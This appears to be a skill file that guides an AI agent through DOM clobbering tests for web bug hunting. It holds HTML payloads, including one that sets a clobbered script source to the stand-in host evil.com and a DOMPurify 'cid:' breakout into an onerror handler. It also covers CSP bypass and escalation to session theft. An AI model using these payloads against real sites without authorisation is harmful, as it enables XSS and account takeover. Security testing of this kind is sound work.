---
name: dom-clobbering
description: "DOM clobbering testing. Use when you have HTML injection but scripts are blocked (sanitizer/CSP) and the page's JS reads a global like config.url or window.x it assumes is safe."
metadata:
  user-invocable: "true"
---

# DOM Clobbering

## Shortcut
When you can inject HTML (no JS), name elements with `id`/`name` to overwrite JS globals the page trusts. Clobber a variable that feeds a dangerous sink (script `src`, `innerHTML`, redirect, CSP nonce/config) to turn benign HTML injection into XSS or a CSP bypass. Test what global the code reads, then clobber it.

## Detection
- Grep the page JS for globals accessed without declaration: `window.X`, `config.url`, `document.getElementById('x')` used as a trusted value.
- Only names that the page never declares: a bare `x` or `window.x || {}` can be taken. A `var x`, `let`, `const` or `function x` in the page wins over your element.
- Inject `<a id=X>` and check in console whether `window.X` now points to your element.

## Payloads
Clobber `x.value` / nested properties:
```html
<form id=x><output id=y>clobbered</output></form>   <!-- x.y.value -->
<a id=x><a id=x name=y href="//evil">                <!-- x.y -->
<form id=x name=y><input id=z></form><form id=x>     <!-- x.y.z -->
```
A URL for `window.cdnDomain`. (For `document.getElementById('cdnDomain')` it is only a second element with that id: the first one in the page wins.)
```html
<a id=cdnDomain name=cdnDomain href="//evil.com/x.js">   <!-- becomes script src -->
```
Deep (iframe srcdoc for a.b.c.d):
```html
<iframe name=a srcdoc="<iframe srcdoc='<a id=c name=d href=cid:x>' name=b>"></iframe>
```
DOMPurify `cid:` trick (keeps `"` to break out):
```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
```

Two elements with the same id (second line of the first block) give a list in Chrome; test other browsers too.

## Bypasses
- Sanitizer allows `id`/`name` attributes (most do) -> clobbering works even when scripts are stripped.
- CSP blocks inline JS but code builds a `<script src>` from a clobberable global -> point it at your allowed/attacker origin.

## Escalation & Impact
- Turn HTML injection into DOM XSS (session theft/ATO) or bypass CSP by controlling a script source/config.

## Proof
- `alert(document.domain)` that ran only through your markup (osm: prove_xss), or the script loaded from your host.

## Do not report
- `window.X` is your element, but no code of the page uses it.

## Tools
- [Dom-Explorer](https://github.com/yeswehack/Dom-Explorer), [DOMClobbering payload list](https://domclob.xyz/domc_markups/list), Burp DOM Invader.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/DOM%20Clobbering
- https://portswigger.net/research/bypassing-csp-via-dom-clobbering
